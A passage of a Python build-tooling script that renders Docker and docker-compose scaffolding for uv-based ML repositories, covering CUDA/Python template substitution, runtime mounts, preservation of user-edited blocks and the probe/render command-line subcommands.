        "{{CUDA_VERSION}}": p.cuda_version,
        "{{CUDNN_VERSION}}": p.cudnn_version,
        "{{CUDA_VARIANT}}": p.cuda_variant,
        "{{UBUNTU_VERSION}}": p.ubuntu_version,
        "{{PYTHON_VERSION}}": p.python_version,
        "{{PROJECT_TITLE}}": p.project_name,
        "{{SERVICE_NAME}}": slug,
        "{{IMAGE_NAME}}": slug,
        "{{CONTAINER_NAME}}": slug,
        "{{EXTRA_APT_PACKAGES}}": " ".join(extra_apt_pkgs),
        "{{CONDITIONAL_RENDERING_LIBS}}": "",
        "{{THIRD_PARTY_DEPS}}": "",
        "{{EXTRA_PIP_INSTALLS}}": "",
        # T10-001: was missing — `# {{EXTRA_ENV_VARS}}` in the Dockerfile template
        # (the P2-11 ENV insertion anchor) leaked through to the rendered output
        # as a literal Jinja-style token.  Empty default keeps the comment line
        # as a clean `# ` so render --force users can still drop ENV lines under
        # the anchor manually without seeing the placeholder syntax.
        "{{EXTRA_ENV_VARS}}": "",
        "{{EXTRA_ENTRYPOINT_STEPS}}": "",
        "{{INSTALL_BLOCK}}": install_block,
        "{{POST_INSTALL_HOOK}}": post_install_hook,
        "{{VULKAN_BLOCK}}": _render_vulkan_block(p),
        "{{TORCH_CUDA_ARCH_BLOCK}}": _render_torch_cuda_arch_block(p),
        "{{ISAACGYM_COMMUNITY_IMAGE}}": DEFAULT_ISAACGYM_COMMUNITY_IMAGE,
    }
    for k, v in replacements.items():
        text = text.replace(k, v)

    # Back-compat: if template lacks {{INSTALL_BLOCK}} (legacy template not yet
    # updated), fall back to the pre-refactor _select_install_strategy logic so
    # the file still builds. Detect by checking whether the legacy Option A
    # marker is still present after substitution.
    if "# --- Option A: uv.lock exists (preferred) ---" in text and "{{INSTALL_BLOCK}}" not in template_text:
        text = _legacy_select_install_strategy(text, p)

    return text


# Legacy install-strategy switching — only used when a template still has the
# Option A/C comment blocks rather than {{INSTALL_BLOCK}}. New templates use
# the placeholder and skip this entirely.
_OPTION_A_BLOCK = """\
# --- Option A: uv.lock exists (preferred) ---
WORKDIR /build
COPY pyproject.toml uv.lock ./
# If workspace members exist, copy their pyproject.toml too:
# COPY packages/<pkg>/pyproject.toml packages/<pkg>/
RUN uv sync --frozen --no-install-project --active --index-strategy unsafe-best-match"""

_OPTION_A_NOLOCKFILE = """\
# --- Option A: uv.lock exists (preferred) ---
# No uv.lock present — skipped. Use Option C instead.
# WORKDIR /build
# COPY pyproject.toml uv.lock ./
# RUN uv sync --frozen --no-install-project --active --index-strategy unsafe-best-match"""

_OPTION_C_COMMENT = """\
# --- Option C: pyproject.toml without lock (less reproducible) ---
# COPY pyproject.toml ./
# RUN uv pip install --no-deps -r pyproject.toml --index-strategy unsafe-best-match"""

_OPTION_C_ACTIVE = """\
# --- Option C: pyproject.toml / setup.py (no lockfile — deps resolved at build time) ---
WORKDIR /build
COPY pyproject.toml setup.py ./
RUN uv pip install . --index-strategy unsafe-best-match"""

_OPTION_C_ACTIVE_NOSETUPY = """\
# --- Option C: pyproject.toml without lock (less reproducible) ---
WORKDIR /build
COPY pyproject.toml ./
RUN uv pip install . --index-strategy unsafe-best-match"""

_SETUPTOOLS_PIN_LINE = (
    "# pin setuptools<81 — sapien/robosuite/etc import pkg_resources "
    "which setuptools>=81 removed.\n"
    "RUN uv pip install \"setuptools>=62.3,<81\" --index-strategy unsafe-best-match\n"
)

_OPTION_A_ANCHOR = "# --- Option A: uv.lock exists (preferred) ---"


def _legacy_select_install_strategy(text: str, p: Probe) -> str:
    """Pre-refactor strategy switching kept for templates that still ship the
    Option A/C comment blocks. New templates use {{INSTALL_BLOCK}}.
    """
    if "needs_setuptools_pin" in (p.quirks or []) and _OPTION_A_ANCHOR in text:
        text = text.replace(_OPTION_A_ANCHOR, _SETUPTOOLS_PIN_LINE + _OPTION_A_ANCHOR, 1)

    if p.has_uv_lock:
        return text

    text = text.replace(_OPTION_A_BLOCK, _OPTION_A_NOLOCKFILE, 1)
    if p.has_setup_py:
        text = text.replace(_OPTION_C_COMMENT, _OPTION_C_ACTIVE, 1)
    else:
        text = text.replace(_OPTION_C_COMMENT, _OPTION_C_ACTIVE_NOSETUPY, 1)
    return text


def find_unresolved(text: str) -> list[str]:
    return sorted(set(re.findall(r"\{\{[#/]?[A-Z_][A-Z0-9_]*\}\}", text)))


_COMPOSE_ENV_ANCHOR = "# <<<EXTENSION_ENV_INSERT_ABOVE>>>"
_COMPOSE_VOLUME_ANCHOR = "# <<<EXTENSION_VOLUME_INSERT_ABOVE>>>"


def _insert_above_anchor(text: str, anchor: str, lines: list[str]) -> str:
    """Insert lines (each indented by caller) immediately above an anchor comment.

    Inserts at the *start of the anchor's line* — the anchor's own leading
    whitespace stays attached to the anchor, and the inserted lines bring their
    own indent. No-op if anchor not present or lines empty.
    """
    if not lines or anchor not in text:
        return text
    idx = text.index(anchor)
    # Walk back to the previous newline so the anchor's indent stays with it.
    line_start = text.rfind("\n", 0, idx) + 1  # +1 to step past the \n itself
    block = "\n".join(lines) + "\n"
    return text[:line_start] + block + text[line_start:]


def _apply_runtime_mounts_and_env(text: str, p: Probe, plan: dict | None) -> str:
    """Insert runtime mounts and env vars into compose yaml.

    Sources, in order:
    1. ``plan.runtime_mounts`` / ``plan.runtime_env_vars`` (agent-curated)
    2. Quirk-driven defaults (e.g. ``is_isaacgym`` ⇒ sibling mount on
       ``../../isaacgym:/workspace/isaacgym``). Quirk defaults are skipped if
       the plan already declares an equivalent mount/env (host or key match).
    """
    quirks = set(p.quirks or [])
    plan_mounts = list((plan or {}).get("runtime_mounts") or [])
    plan_envs = list((plan or {}).get("runtime_env_vars") or [])

    # Quirk-driven defaults
    if "is_isaacgym" in quirks:
        if not any(m.get("host") == "../../isaacgym" for m in plan_mounts):
            plan_mounts.append({
                "host": "../../isaacgym",
                "container": "/workspace/isaacgym",
                "ro": False,
                "evidence": "auto: is_isaacgym quirk",
            })

    env_lines = [f"      - {e['key']}={e['value']}" for e in plan_envs]
    mount_lines = []
    for m in plan_mounts:
        suffix = ":ro" if m.get("ro") else ""
        mount_lines.append(f"      - {m['host']}:{m['container']}{suffix}")

    text = _insert_above_anchor(text, _COMPOSE_ENV_ANCHOR, env_lines)
    text = _insert_above_anchor(text, _COMPOSE_VOLUME_ANCHOR, mount_lines)
    return text


def _audit_rendered_compose(text: str, out_name: str) -> None:
    """Refuse to write a from-scratch compose whose ``image:`` default hardcodes a maintainer.

    See agents/env-generator.md meta-bug L1-0.
    """
    bad = re.search(
        r"^\s*image:\s*\$\{IMAGE:-(?!\$\{REGISTRY_USER:-)[a-z0-9_-]+/",
        text,
        re.MULTILINE,
    )
    if bad:
        sys.exit(
            f"\nAUDIT FAIL [{out_name}]: rendered compose `image:` default leaks "
            f"a hardcoded Hub user ({bad.group(0).strip()!r}).\n"
            f"Allowed defaults: `${{IMAGE:-<slug>:local}}` or "
            f"`${{IMAGE:-${{REGISTRY_USER:-local}}/<slug>...}}`. "
            f"See agents/env-generator.md meta-bug L1-0."
        )


def _print_probe(p: Probe) -> None:
    print(f"\n=== Probe results ===")
    print(f"  project_name:      {p.project_name}")
    cuda_note = {
        "torch-pin":   "  (from torch+cuXXX in dep files)",
        "host-driver": "  (from host nvidia-smi driver capability — no torch dep pinned)",
        "default":     "  (static default; no torch+cuXXX, no host nvidia-smi)",
    }.get(p.cuda_source, "")
    print(f"  python_version:    {p.python_version}")
    print(f"  cuda_version:      {p.cuda_version}{cuda_note}")
    print(f"  cudnn_version:     {p.cudnn_version}")
    print(f"  cuda_variant:      {p.cuda_variant}")
    base = _compute_base_image(p)
    src_note = {
        "hub-api":      "  (auto-resolved via Docker Hub API)",
        "static-table": "  (offline fallback to KNOWN_CUDA_TAGS)",
        "synthesized":  "  (last-ditch synthesis; may not exist on Docker Hub)",
    }.get(p.cuda_tag_source, "")
    print(f"  base_image:        {base}{src_note}")
    print(f"  has_uv_lock:       {p.has_uv_lock}")
    print(f"  has_pyproject:     {p.has_pyproject}")
    print(f"  has_setup_py:      {p.has_setup_py}")
    print(f"  has_requirements:  {p.has_requirements}")
    print(f"  quirks:            {p.quirks or []}")
    print(f"  readme_path:       {p.readme_path or '(none)'}")
    print(f"  markdown_files:    {len(p.markdown_files or [])} indexed")
    if p.existing_dockerfiles:
        print(f"  existing_dockerfiles: {p.existing_dockerfiles}  (agent reads these as install evidence)")
    else:
        print(f"  existing_dockerfiles: (none — pure README-driven flow)")
    print(f"  classification:    {p.classification}  (filled by agent after reading markdown)")


# ============================================================================
# Subcommands
# ============================================================================

def _validate_repo_signals(repo: Path) -> None:
    """Common gate: must have at least one uv signal; warn on conda/poetry/pipenv coexistence."""
    has_uv_signals = any(
        (repo / f).is_file() for f in
        ("uv.lock", "pyproject.toml", "requirements.txt", "setup.py")
    )
    forbidden = check_forbidden(repo)

    if not has_uv_signals:
        msg = f"error: {repo} contains no pyproject.toml/uv.lock/requirements.txt/setup.py."
        if forbidden:
            msg += f"\n       Detected {', '.join(forbidden)} — this skill only supports uv. Migrate first."
        sys.exit(msg)

    if forbidden:
        print(
            f"warning: detected {', '.join(forbidden)} alongside uv/pip files.\n"
            f"         Rendering uv-based docker/ anyway; remove those files to avoid confusion.",
            file=sys.stderr,
        )


def _apply_cli_overrides(p: Probe, args) -> None:
    if getattr(args, "project_name", None):
        p.project_name = args.project_name
    if getattr(args, "python", None):
        p.python_version = args.python
    if getattr(args, "cuda", None):
        p.cuda_version = args.cuda
        try:
            p.cudnn_version = "cudnn9" if int(args.cuda.split(".")[0]) >= 12 else "cudnn8"
        except (ValueError, IndexError):
            pass
    if getattr(args, "cuda_variant", None):
        p.cuda_variant = args.cuda_variant
        if args.cuda_variant == "devel" and "needs_devel_base" not in (p.quirks or []):
            p.quirks.append("needs_devel_base")
        if args.cuda_variant == "devel" and "needs_torch_cuda_arch" not in (p.quirks or []):
            p.quirks.append("needs_torch_cuda_arch")


def _preserve_user_blocks(rendered: str, existing_path: Path) -> str:
    """P0-7 fix: preserve user-edited blocks across `--force` re-render.

    Scans existing file for `# nautilus-preserve-begin` / `# nautilus-preserve-end`
    sentinel pairs (the begin/end tokens may also be `// nautilus-preserve-begin`
    or any line containing the literal string). Each block from the existing file
    is merged into the rendered output:

      - If rendered has matching sentinel pairs (same count or fewer): pair-wise
        replace rendered's block content with existing's.
      - If rendered has fewer pairs (e.g. user added a block where template has
        none): the unmatched existing blocks are appended at the end of rendered
        with a `# Preserved across --force re-render (P0-7)` header.

    No-op when existing file doesn't exist or contains no sentinel pairs.
    """
    if not existing_path.is_file():
        return rendered

    BEGIN, END = "nautilus-preserve-begin", "nautilus-preserve-end"
    existing_text = existing_path.read_text()
    if BEGIN not in existing_text:
        return rendered

    def _extract(text: str) -> list[str]:
        out, lines, i = [], text.splitlines(keepends=True), 0
        while i < len(lines):
            if BEGIN in lines[i]:
                start, j = i, i + 1
                while j < len(lines) and END not in lines[j]:
                    j += 1
                if j < len(lines):
                    out.append("".join(lines[start:j + 1]))
                    i = j + 1
                else:
                    break
            else:
                i += 1
        return out

    existing_blocks = _extract(existing_text)
    if not existing_blocks:
        return rendered

    rendered_blocks = _extract(rendered)
    result = rendered
    for r_block, e_block in zip(rendered_blocks, existing_blocks):
        result = result.replace(r_block, e_block, 1)

    extra = existing_blocks[len(rendered_blocks):]
    if extra:
        if not result.endswith("\n"):
            result += "\n"
        result += "\n# Preserved across `--force` re-render (P0-7 sentinel):\n"
        result += "\n".join(extra)
        if not result.endswith("\n"):
            result += "\n"
    return result


def _render_to_disk(repo: Path, p: Probe, plan: dict | None, force: bool) -> None:
    """Shared render pipeline used by `render` and `all`."""
    out_dir = repo / "docker"
    if out_dir.exists() and not force:
        sys.exit(f"\nerror: {out_dir} already exists. Pass --force to overwrite.")
    out_dir.mkdir(parents=True, exist_ok=True)

    quirks = set(p.quirks or [])
    all_unresolved: set[str] = set()
    print()
    for tpl_name, out_name in TEMPLATE_FILES:
        tpl_path = TEMPLATES_DIR / tpl_name
        if not tpl_path.is_file():
            sys.exit(f"error: template {tpl_path} missing")
        rendered = render_file(tpl_path.read_text(), p, plan=plan)

        if out_name.startswith("docker-compose."):
            rendered = _apply_runtime_mounts_and_env(rendered, p, plan)
            _audit_rendered_compose(rendered, out_name)

        all_unresolved.update(find_unresolved(rendered))

        out_path = out_dir / out_name
        # P0-7: merge user-edited preserve blocks before writing.
        rendered = _preserve_user_blocks(rendered, out_path)
        out_path.write_text(rendered)
        if out_name in EXECUTABLE_FILES:
            mode_bits = out_path.stat().st_mode
            out_path.chmod(mode_bits | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
        print(f"  wrote {out_path}")

    # Conditional file writes (driven by quirks):
    #   needs_vulkan_icd → docker/nvidia_icd.json + nvidia_layers.json (static)
    #   is_isaacgym       → docker/setup.sh (rendered from template)
    if "needs_vulkan_icd" in quirks:
        vulkan_dir = TEMPLATES_DIR / "vulkan"
        for fname in ("nvidia_icd.json", "nvidia_layers.json"):
            src = vulkan_dir / fname
            if not src.is_file():
                sys.exit(
                    f"error: Vulkan template {src} missing — required by needs_vulkan_icd quirk"
                )
            dst = out_dir / fname
            dst.write_text(src.read_text())
            print(f"  wrote {dst}")

    if "is_isaacgym" in quirks:
        tpl = TEMPLATES_DIR / "setup.sh.isaacgym.template"
        if not tpl.is_file():
            sys.exit(
                f"error: IsaacGym setup.sh template {tpl} missing — required by is_isaacgym quirk"
            )
        rendered_setup = render_file(tpl.read_text(), p, plan=plan)
        all_unresolved.update(find_unresolved(rendered_setup))
        out_path = out_dir / "setup.sh"
        out_path.write_text(rendered_setup)
        out_path.chmod(out_path.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)
        print(f"  wrote {out_path}")

    if all_unresolved:
        print(f"\nwarning: unresolved placeholders (fill in manually):", file=sys.stderr)
        for ph in sorted(all_unresolved):
            print(f"  {ph}", file=sys.stderr)

    _write_docker_env(out_dir, _slug(p.project_name))


_DOCKER_ENV_MARKER = "# nautilus-managed defaults"
_DOCKER_ENV_TEMPLATE = (
    "{marker} for docker compose.\n"
    "# Step 5.5 (image conflict pre-check) may rewrite IMAGE to switch tag\n"
    "# without overwriting <slug>:local. Edit IMAGE only; leave the marker line.\n"
    "IMAGE={slug}:local\n"
)


def _write_docker_env(out_dir: Path, slug: str) -> None:
    """Write a default ``docker/.env`` so docker compose picks up ``IMAGE=`` automatically.

    Idempotency: if the file already exists and was previously written by us
    (first line contains ``_DOCKER_ENV_MARKER``), overwrite it with the fresh
    default. If the file exists without the marker, leave it alone — the user
    has their own .env we must not clobber.
    """
    env_path = out_dir / ".env"
    if env_path.exists():
        try:
            first_line = env_path.read_text().splitlines()[:1]
        except OSError:
            first_line = []
        if not first_line or _DOCKER_ENV_MARKER not in first_line[0]:
            print(f"  kept user-owned {env_path} (no nautilus marker)")
            return
    env_path.write_text(_DOCKER_ENV_TEMPLATE.format(marker=_DOCKER_ENV_MARKER, slug=slug))
    print(f"  wrote {env_path}")


def do_probe(args) -> None:
    repo = args.repo.resolve()
    if not repo.is_dir():
        sys.exit(f"error: repo root {repo} is not a directory")
    _validate_repo_signals(repo)

    p = probe_repo(repo)
    _apply_cli_overrides(p, args)
    _print_probe(p)

    if args.dry_run:
        print(f"\n[dry-run] would write {repo / '.nautilus' / 'probe.json'}")
        return

    probe_path = write_probe_json(p, repo)
    print(f"\nwrote {probe_path}")
    print(
        f"({len(p.markdown_files or [])} markdown files indexed; "
        f"classification field is 'unknown' until env-generator agent fills it)"
    )
    print(f"\nnext step: env-generator agent reads README + markdown, writes install_plan.json + classification fields.")


def do_render(args) -> None:
    repo = args.repo.resolve()
    if not repo.is_dir():
        sys.exit(f"error: repo root {repo} is not a directory")

    probe_dict = read_probe_json(repo)
    if probe_dict is None:
        sys.exit(
            f"error: {repo}/.nautilus/probe.json missing.\n"
            f"       Run `python render_base.py probe {repo}` first."
        )
    p = _probe_from_dict(probe_dict)
    _apply_cli_overrides(p, args)

    plan = read_install_plan_json(repo)
    if plan is None:
        print(
            f"note: no install_plan.json — falling back to legacy Option A/C heuristic.",
            file=sys.stderr,
        )

    _print_probe(p)
    if args.dry_run:
        print(f"\n[dry-run] would write:")
        for _, out_name in TEMPLATE_FILES:
            print(f"  {repo / 'docker' / out_name}")
        return

    _render_to_disk(repo, p, plan, args.force)
    print(f"\nnext steps:")
    print(f"  cd {repo}")
    print(f"  bash docker/check_prereqs.sh")
    print(f"  docker compose -f docker/docker-compose.headless.yaml build")
    print(f"  docker compose -f docker/docker-compose.headless.yaml up -d")


def do_all(args) -> None:
    """Legacy single-shot: probe + render together. Reads install_plan.json if it exists."""
    repo = args.repo.resolve()
    if not repo.is_dir():
        sys.exit(f"error: repo root {repo} is not a directory")
    _validate_repo_signals(repo)

    p = probe_repo(repo)
    _apply_cli_overrides(p, args)
    _print_probe(p)

    if args.dry_run:
        print(f"\n[dry-run] would write:")
        for _, out_name in TEMPLATE_FILES:
            print(f"  {repo / 'docker' / out_name}")
        return

    plan = read_install_plan_json(repo)
    if plan is None:
        print(f"\nnote: no install_plan.json — using legacy Option A/C heuristic.", file=sys.stderr)

    _render_to_disk(repo, p, plan, args.force)
    probe_path = write_probe_json(p, repo)
    print(f"  wrote {probe_path}")
    print(
        f"        ({len(p.markdown_files or [])} markdown files indexed; "
        f"classification field is 'unknown' until env-generator agent fills it)"
    )

    print(f"\nnext steps:")
    print(f"  cd {repo}")
    print(f"  bash docker/check_prereqs.sh")
    print(f"  docker compose -f docker/docker-compose.headless.yaml build")
    print(f"  docker compose -f docker/docker-compose.headless.yaml up -d")


def main() -> None:
    argv = sys.argv[1:]
    if argv and argv[0] in ("probe", "render", "all"):
        cmd = argv[0]
        argv = argv[1:]
    else:
        cmd = "all"  # back-compat for `python render_base.py <repo>`

    parser = argparse.ArgumentParser(
        prog=f"render_base.py {cmd}" if cmd != "all" or (sys.argv[1:2] == ["all"]) else "render_base.py",
        description=f"Render docker/ scaffolding ({cmd} subcommand).",
    )
    parser.add_argument("repo", type=Path, help="Repo root (must contain pyproject.toml or requirements.txt)")
    parser.add_argument("--dry-run", action="store_true", help="Print probe / would-write list, write nothing")
    parser.add_argument("--force", action="store_true", help="Overwrite existing docker/")
    parser.add_argument("--python", help="Override Python version (e.g. 3.11)")
    parser.add_argument("--cuda", help="Override CUDA version (e.g. 12.1)")
    parser.add_argument("--cuda-variant", choices=["devel", "runtime"], help="Override CUDA base variant")
    parser.add_argument("--project-name", help="Override project name")
    args = parser.parse_args(argv)

    if cmd == "probe":
        do_probe(args)
    elif cmd == "render":
        do_render(args)
    else:
        do_all(args)


if __name__ == "__main__":
    main()
